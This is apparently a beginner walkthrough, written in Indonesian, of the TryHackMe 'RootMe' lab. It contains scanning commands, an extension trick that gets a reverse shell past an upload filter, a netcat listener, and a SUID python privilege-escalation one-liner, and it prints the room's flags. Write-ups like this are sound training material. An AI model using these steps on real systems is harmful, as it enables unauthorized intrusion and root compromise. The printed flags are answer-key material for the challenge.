---
title: TryHackMe RootMe Challenge | Full Walkthrough
tags:
  - Boot2Root
  - Linux
  - TryHackMe
language: ID
---

<h1><center>TryHackMe RootMe Challenge <br> Full Walkthrough</center></h1>

> Description: A ctf for beginners, can you root me?
> Difficulty: Easy

![image](https://hackmd.io/_uploads/ByQZqzK7-x.png)

## Task 1: Desploy the machine
> First, let's get information about the target.

Kita diminta untuk menggunakan VPN dengan konfigurasi file dari TryHackMe, kita tinggal masuk ke networknya dengan download dari access page pada web TryHackMe nya. Lalu kita dapat deploy machine nya untuk dapatkan IP nya.

![image](https://hackmd.io/_uploads/rkTmjGKQWe.png)

## Task 2: Reconnaissance
> First, let's get information about the target.

### Q1 : Scan the machine, how many ports are open?
Pertama kita lakukan nmap terhadap IP nya untuk lihat port apa saja dan berapa yang terbuka.
```bash
nmap -sCV <Machine IP>
```
![image](https://hackmd.io/_uploads/Sk_72GtQZg.png)

Kita dapat 2 port yang terbuka disini

#### Answer: 2

### Q2: What version of Apache is running?
Kita dapat informasi ini dari hasil nmap kita yang pertama, dimana versi Apache yang dijalankan adalah versi `2.4.41`.
![image](https://hackmd.io/_uploads/r1sk6MKmbx.png)

#### Answer: 2.4.41

### Q3: What service is running on port 22?
Pada service yang berjalan pada port ini umumnya adalah SSH.
> SSH (Secure Shell) adalah protokol jaringan yang digunakan untuk login, menjalankan perintah, dan mengelola server secara remote dengan aman.

Kita juga dapat mengetahui hal ini dari hasil nmap kita sebelumnya,
![image](https://hackmd.io/_uploads/BJ05pftmbe.png)

#### Answer: ssh

### Q3: Find directories on the web server using the GoBuster tool.
> No answer needed

### Q4: What is the hidden directory?
Untuk dapatkan ini, kita bisa mencoba directory busting, disini saya menggunakan gobuster untuk melakukannya.
```bash
gobuster dir --url http://<machine_ip>/ --wordlist <wordlist_directory>
```
![image](https://hackmd.io/_uploads/B1PvCGtm-e.png)

Kita menemukan beberapa direktori disini, dan ada 2 yang menarik yaitu pada ````/panel```` dan ```/uploads```.

#### Answer: /panel/


## Task 3: Getting a shell
> Find a form to upload and get a reverse shell, and find the flag.

### Q5: user.txt
Untuk mendapatkan flag usernya, kita pertama dapat melakukan reverse shell pada servernya. Kita pertama dapat membuat file reverse shellnya yang nantinya akan di akses dari web UI melalui route/direktori `/uploads`.
Kita dapat generate/buat reverse shellnya dengan menggunakan reverse shell generator yang ada di Internet.
> {%preview https://www.revshells.com/ %}

![image](https://hackmd.io/_uploads/rkEtI7tQWg.png)

Masukkan IP yang tersambung pada VPN TryHackMe dan Port yang akan digunakan untuk listening,

![image](https://hackmd.io/_uploads/BkUbF7KQWe.png)

Kita bisa membuat filenya terlebih dahulu lalu membukanya di code editor dan paste kode untuk reverse shellnya disana.

Jika kita coba save dengan extension `.php` maka file kita akan ditolak oleh server dan kita tidak bisa menguploadnya,
![image](https://hackmd.io/_uploads/Hk--zfeEWl.png)

Maka dari itu disini kita akan menyimpannya sebagai `.phtml`, karena secara perilaku kedua extension ini sama, sama - sama dapat di isi kode php dan dapat menjalankan kode php dari sana.

![image](https://hackmd.io/_uploads/ry0kw7Ymbl.png)

Selanjutnya kita upload filenya pada route `/uploads`.

![image](https://hackmd.io/_uploads/By_CImF7bl.png)

![image](https://hackmd.io/_uploads/S1PXv7Fmbx.png)

Selanjutnya kita dapat melakukan listening pada port yang kita masukkan pada web reverse shell generator tadi,
```bash
nc -lnvp 4444
```

![image](https://hackmd.io/_uploads/rkpwwQY7Zg.png)

Setelahnya, kita tinggal akses/buka pada ```/uploads/<file_name.phtml>```,

![image](https://hackmd.io/_uploads/SJEg_7KmZg.png)

Kita bisa cek pada terminal tempat kita membuka port tadi, dan seharusnya disana kita sudah dapat revese shellnya,

![image](https://hackmd.io/_uploads/HJMV_7KXbl.png)

Sebelum kita melakukan apapun, kita harus stabilize shellnya terlebih dahulu, dengan running command ini,
```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

Selanjutnya kita bisa mencari file dengan nama "user.txt" pada semua direktori yang ada.

![image](https://hackmd.io/_uploads/B1ut_7Km-x.png)

Akan ada 1 file yang terlihat valid dan tidak berstatus ```permission denied```.

![image](https://hackmd.io/_uploads/rka-9QYmZx.png)


Kita tinggal lakukan cat terhadap file itu untuk melihat isinya dan kita dapatkan flagnya.
```bash
cat /var/www/user.txt
```

![image](https://hackmd.io/_uploads/SJwMqmF7bl.png)
#### Answer: THM{y0u_g0t_a_sh3ll}

## Task 3: Privilege escalation
> Now that we have a shell, let's escalate our privileges to root.

### Q6: Search for files with SUID permission, which file is weird?
Kita dapat melakukan pencarian massal seperti yang kita lakukan untuk mendapat file user.txt yang tadi. Namun kali ini kita filter yaitu kita hanya cari file yang dimiliki oleh root.
```bash
find / -type f -user root -perm -4000 2>/dev/null
```
![image](https://hackmd.io/_uploads/r1p0i7tm-x.png)

Ada 1 yang menarik disana, yaitu adanya binary python 2.7 yang dapat kita manfaatkan untuk privilege escalation.

#### Answer: /usr/bin/python

### Q7: Find a form to escalate your privileges.
> No answer needed

### Q8: root.txt
Karena python dimiliki oleh root, maka eksekusi python akan berjalan dengan privilege root. Ini memungkinkan kita eksekusi shell dengan flag -p agar privilege tidak drop dan kita dapat shell root.

Disini saya akan gunakan command dari github page yang menyediakan daftar binary Unix yang dapat digunakan untuk bypass security restriction.

{%preview https://gtfobins.github.io/gtfobins/python/#shell %}

![image](https://hackmd.io/_uploads/BJTu2mKQWl.png)

Selanjutnya kita bisa jalankan saja commandnya dan cek apakah user sudah berganti ke root.
```bash
python -c 'import os; os.execl("/bin/sh","sh", "-p")'
```

![image](https://hackmd.io/_uploads/SJUw2XtQbx.png)

Terakhir kita tinggal buka/lihat isi dari file root.txt yang ada pada folder root.
```bash
cat /root/root.txt
```

![image](https://hackmd.io/_uploads/H1F237KQZg.png)


#### Answer: THM{pr1v1l3g3_3sc4l4t10n}


